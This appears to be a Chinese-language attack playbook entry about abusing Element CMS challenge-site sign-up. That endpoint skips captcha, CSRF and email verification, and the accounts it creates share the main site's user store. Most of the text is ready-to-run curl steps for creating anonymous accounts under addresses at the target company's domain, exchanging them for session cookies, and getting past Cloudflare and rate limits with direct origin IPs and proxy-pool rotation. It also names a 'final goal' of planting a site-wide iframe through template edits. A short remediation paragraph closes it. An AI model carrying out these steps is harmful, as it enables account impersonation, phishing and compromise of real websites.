# Element CMS 统一用户库 —— 挑战站 sign-up 注册校验缺失（免 reCAPTCHA / 免 CSRF / 不验邮箱所有权）

## 结论

`POST /challenge/<challenge_name>/sign-up?challenge_name=<challenge_name>`（`with_password=true`）是一条**完全无校验的造号通道**：不需要 Cookie、不需要 reCAPTCHA/图形码、不强制 CSRF token、不发也不校验邮箱确认信（可用任意不持有的地址，含目标企业域）。造出的账号与主站共用同一用户库，可立即在 `POST /<domain>/user/api/signin` 换取 `__mut` 会话，并额外拿到跨子域 `VMSID` cookie。

## 影响

- 无限量匿名注册（无邮箱所有权门槛）→ 可批量占用/冒用未注册的企业域地址，为钓鱼、社工、试用/订阅滥用、后续撞库提供前置资产。
- 统一账号体系（挑战站 ↔ 主站 Element 用户服务）互联，注册侧控制缺失直接扩大主站用户库规模与攻击面。
- **不直接给管理权限**：`/admin/` 仍是同一静态 SPA 壳，权限字段注入被丢弃（见“阴性边界”）。

## 前置条件

1. 目标存在挑战站（Rails 风 `/challenge/<name>/*`，`challenge_name` 可从 URL/表单取）与 Element 主站用户服务（响应头常见 `x-powered-by: Element`、`nginx/1.24.0`）。
2. 目标前置 Cloudflare：先拿到挑战站 ELB 与主站 CloudFront 边缘 IP，用 `--resolve` 直连；本机若挂系统代理必须 `--noproxy '*'`，否则流量被拉回 CF 撞 `403 cf-mitigated: challenge`。
3. 无需任何凭据/Cookie/CSRF token（部分实例强校验 CSRF，见排查表）。

## 复现步骤

### 1) 匿名造号（免 captcha、免邮箱验证）

```bash
curl -sk -D - --noproxy '*' \
  --resolve secure.<domain>:443:<ELB_IP> \
  -H 'X-Requested-With: XMLHttpRequest' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'challenge_name=homebuyer&with_password=true&user[name]=<NAME>&user[email]=<EMAIL>&user[password]=<PASSWORD>&user[password_confirmation]=<PASSWORD>' \
  'https://secure.<domain>/challenge/homebuyer/sign-up?challenge_name=homebuyer'
```

期望 `HTTP 200` + `text/javascript`，响应体含：

```js
FtAmplitudeEvent.trackSignupAndIdentify({ name:'<NAME>', email:'<EMAIL>', created_at:'<TS>', signup_path:'/challenge/homebuyer/sign-up' });
```

判据要点：
- 换成**你不拥有**的地址（含 `@<目标企业域>` 且从未注册）再发一次，仍 200 成功 → 不校验邮箱所有权。
- 全程无 reCAPTCHA/turnstile 字段、无 `g-recaptcha-response`，不带 `authenticity_token` 也能过 → 注册侧校验缺失。

### 2) 同一凭据换主站会话（统一用户库）

```bash
curl -sk -D - --noproxy '*' \
  --resolve <domain>:443:<CF_EDGE_IP> \
  -H 'Content-Type: application/json' \
  --data '{"email":"<EMAIL>","password":"<PASSWORD>"}' \
  'https://<domain>/user/api/signin'
```

期望 `200`：

```json
{"status":"success","data":{"email":"<EMAIL>","uid":"<UID>","jti":"<JTI>"}}
```

响应头：

```
Set-Cookie: __mut=<HS256 JWT>; ...; Domain=.<domain>
Set-Cookie: encoded_id=<UID>; Domain=.<domain>
Set-Cookie: VMSID=<hex>%3Aj2; domain=.<domain>; path=/      # 仅登录态下发，匿名不可得
```

### 3) 证明会话真实有效（别只信 Set-Cookie）

```bash
curl -sk --noproxy '*' --resolve <domain>:443:<CF_EDGE_IP> \
  -H 'Cookie: __mut=<JWT>' --data '' \
  'https://<domain>/user/api/whoami'
```

期望 200 且 `data.email/uid/jti` 与步骤 2 一致。

### 4) 阴性边界（必测，决定定级）

- 造号时附加 `user[pm]` / `user[is_pm]` / `user[admin]` / `user[is_admin]` / `user[staff]` / `user[role]` / `user[editor]` / `paid=true` → 全部被强参数丢弃，`whoami` 字段集不变。
- 带 `__mut` 访问 `/admin/` → 200 且**体积与匿名访问完全一致**（本例 133500B 静态 SPA / 软 404 壳），`/admin/api/user/` → 404。
- 用自建 `@<目标企业域>` 账号登录 → 同样无特权。

→ 该通道只给**普通用户会话**，不是管理员，不能直接落到“改模板植入全站 iframe”的最终目标；它属于账号体系/注册控制缺陷面。

## 失败原因排查

| 现象 | 原因 | 处理 |
|---|---|---|
| 403 + `cf-mitigated: challenge` + "Just a moment..." | 走了代理/未直连边缘，被 CF 拦 | 加 `--noproxy '*'`，`--resolve` 到 ELB/CF 边缘 IP，或换代理池出口 |
| 404 / 默认站 | `--resolve` IP 与 Host 不匹配 | 用被动 DNS/证书/历史解析确认真实边缘 IP |
| 422 / CSRF 报错 | 该实例强校验 Rails CSRF | 先 `GET /challenge/<name>/sign-up` 取 hidden `authenticity_token` 再 POST；或走两步：step1 建号（name/email）→ `GET /challenge/<name>?email=..&next_action=sign-up&show_password_modal=true` 取 token → step2 `with_password=true&user[password]=..` |
| 200 但没有口令 | 目标未开 `with_password` 单步通道 | 按上一条走两步设密 |
| 429 / 限流 | 站内有 IP 频控（本例未观察到） | 降速或代理池轮换 |

## 关联条目（避免误读/重走）

- 权限字段注入阴性：`element-cms-money-users-signup-login-mass-assignment-negativ`（pm/is_admin 等在三处注入全部无效、`/admin/` 恒软 404）——本条是**注册校验缺失的阳性面**，那条是**提权阴性面**，互补。
- 同挑战站找回口令侧：`secure-money-ft-challenge-forgot-password-email-enum-oracle`（`/ft_challenge_users/send_forgot_password_email` 匿名邮箱枚举 + 触发重置）。
- 主站登录/枚举面：`element-cms-user-signin-state-unauth-account-enum-no-lockout`。

## 修复建议方向

服务端强制 reCAPTCHA + 速率限制、强制 CSRF token、强制邮箱确认（未验证前账号不可用、不可换取主站会话）、在统一用户库中区分“未验证/已验证邮箱”、禁止单步 `with_password=true` 直接产出可登录账号。
